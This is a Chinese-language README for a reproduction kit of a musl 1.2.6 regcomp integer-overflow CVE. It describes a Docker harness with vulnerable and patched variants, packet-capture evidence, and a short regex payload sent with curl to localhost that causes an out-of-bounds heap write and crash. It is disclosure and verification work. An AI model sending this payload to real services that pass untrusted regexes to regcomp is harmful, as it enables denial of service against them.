# musl 1.2.6 —— regcomp 整数溢出（CVE-2026-162324）复现交付

本目录是 musl **1.2.6**（< 1.2.7，受 CVE-2026-107891 与 CVE-2026-162324 影响）的通用复现镜像
（`role=repro`，单镜像）与 CVE-2026-162324 的 PoC / 抓包证据 / 复现报告。

- 漏洞：musl libc `regcomp()` 多处整数溢出（CWE-190），可致错误分配大小与越界堆写；上游公告
  指出这是 CVE-2026-107891 修复不完整、未考虑「n=2048, k=512」情形所致。应用需把不可信
  正则表达式交给 `regcomp()`。
- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-162324.md`
- PoC：`poc/cve-2026-162324.py`；证据：`evidence/CVE-2026-162324.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`

## 镜像

- 交付镜像 tag：`musl:1.2.6`；digest：`sha256:8dcffa3d36d91bd2b7f4004dd1bc576bc941567bd00ca8614cfdd79b8be9e94c`
- 外部 tar（不在交付目录内，sha256/tar_bytes 以 `MANIFEST.json` 为准）：`tar_sha256` 与
  `tar_bytes` 见 `MANIFEST.json` 的 `image` 对象
- 构建：多阶段 Docker 构建（`musl_1.2.6_build/` 内 Dockerfile 等为构建文件，不在交付目录内）：
  - builder（debian:bookworm-slim + gcc/make/patch）：从官方 `musl-1.2.6.tar.gz`（sha256
    `d585fd3b613c66151fc3249e8ed44f77020cb5e6c1e635a616d3f9f82460512a`）编译两次 musl：
    stock 1.2.6（受影响）与 1.2.6 + 两枚上游补丁（修复版对照）；并用 `musl-gcc -static -O2`
    编译同一个 HTTP harness（`server.c`）
  - final：alpine:3.20 只拷贝两个静态二进制与 `start.sh`（镜像 8,266,168 字节，瘦身审计见
    `MANIFEST.json` 的 `image.slimming`）
- 镜像本身不含私有前缀；tar 与镜像名按原样导入即可。

## 导入镜像

```bash
docker load -i <外部 tar 目录>/<镜像 tar 文件>
docker image inspect musl:1.2.6 --format '{{.Id}}'
#   -> sha256:8dcffa3d36d91bd2b7f4004dd1bc576bc941567bd00ca8614cfdd79b8be9e94c
```

## 启动

```bash
docker run -d --name musl_162324 \
  -p 127.0.0.1:20080:8080 \
  -p 127.0.0.1:20081:8081 \
  musl:1.2.6
curl -sS --noproxy '*' http://127.0.0.1:20080/health
#   -> {"ok":true,"variant":"musl-1.2.6-stock","libc":"musl-1.2.6-stock"}
```

容器内端口：

| 端口 | 作用 |
|---|---|
| 8080 | `musl-regcomp-vuln`：**stock musl 1.2.6**（受影响，PoC 的 `--target`） |
| 8081 | `musl-regcomp-fixed`：**musl 1.2.6 + 两枚上游补丁**（修复版对照；PoC 自动用 target 端口 +1） |

接口（每个 `POST /regcomp` 在 `fork()` 子进程里调用 `regcomp(REG_EXTENDED|REG_NOSUB)`，
父进程 `waitpid()` 报告子进程返回码/终止信号；崩溃被隔离在子进程，服务仍可继续服务）：

- `GET /health` → `{"ok":true,"variant":"...","libc":"..."}`
- `POST /regcomp`（body = 原始 ERE 字节）→
  `{"variant":"...","regex_len":N,"regcomp_rc":R,"signal":S,"crashed":bool,"elapsed_ms":M}`

## 触发

```
regex = "[" + "a"*2048 + "]" + "+"*1024      (3074 字节)
```

- 字符集 `[a…a]` 的 2048 个位置都共用位置号 0；每个 `+` 让 `counts[0]` 增加 2048×2048，
  1024 个 `+` 共累计 2^32+2048 次，回绕成 2048；`regcomp()` 只分配 2051 个 transfer 项
  （56B×2051）而真实需要约 2^32 个 → 第二次 `tre_ast_to_tnfa()` 越界堆写 → 子进程被 SIGSEGV(11) 杀死。
- CVE 点名的 `n=2048, k=512`（`[a…a]` + 512 个 `+`）：`counts[0]` 回绕为负 → 约 112 GiB 的
  错误分配失败 → `regcomp` 返回 `REG_ESPACE(12)`（无崩溃，但已发生整数溢出）。
- 修复版（两枚上游补丁）对两种输入都返回 `REG_ESPACE(12)`，不崩溃。

## 复现步骤

```bash
# 一体化：生成 nonce → 抓包 → 跑 PoC → 校验 nonce → 回写 MANIFEST
bash <kit>/scripts/repro-verify.sh poc/cve-2026-162324.py \
    --target http://127.0.0.1:20080 --cve CVE-2026-162324 \
    --capture-port 20080 --timeout 180 --update-manifest

# 快速手工复核
RE="[$(printf 'a%.0s' $(seq 1 2048))]$(printf '+%.0s' $(seq 1 1024))"
curl -sS --noproxy '*' -X POST --data-binary "$RE" http://127.0.0.1:20080/regcomp
#   -> {"variant":"musl-1.2.6-stock","regex_len":3074,"regcomp_rc":-1,"signal":11,"crashed":true,"elapsed_ms":~7600}
curl -sS --noproxy '*' -X POST --data-binary "$RE" http://127.0.0.1:20081/regcomp
#   -> {"variant":"musl-1.2.6-patched","regex_len":3074,"regcomp_rc":12,"signal":0,"crashed":false,"elapsed_ms":~1200}
```

## 证据

- `evidence/CVE-2026-162324.pcap`：120 帧，27,808 字节，sha256
  `e00adbbf2ecbf9018882461cc1440e9df0043b9eb55c818ec83841db66fe2ea6`，filter `tcp port 20080`，
  含本次运行 nonce（见 `MANIFEST.json` 的 `nonce` 字段）
- `poc/cve-2026-162324.py`：单文件、仅标准库，末行 `REPRO_VERDICT: PASS ...`；含 3 组对照 + 2 组触发

## 边界

- 只证明到「越界堆写 + 可预测崩溃（DoS）」；未验证任意代码执行、32 位 va、其他架构。
- 需要「不可信正则交给 regcomp」的应用侧前提，未评估具体真实应用的可达性。
- musl 1.2.7 未发布（2026-12-30 时最新为 1.2.6）；修复版对照是 1.2.6 + 官方两枚补丁重新编译。

## 复现状态（自动生成）

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162324 | PASS | 120 | evidence/CVE-2026-162324.pcap | poc/cve-2026-162324.py | REPORT-CVE-2026-162324.md | stock musl 1.2.6 regcomp on '['+'a'*2048+']'+'+'*1024 wrapped the int transition counter (2^32+2048 -> 2048) and allocated 2051 transition slots for ~2^32 transitions -> OOB heap write -> child killed by SIGSEGV(11); n=2048,k=512 case -> REG_ESPACE(12) after huge wrong allocation; benign 'a+b*' -> regcomp_rc=0; patched musl 1.2.6 (both upstream patches) -> REG_ESPACE(12) without crash |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
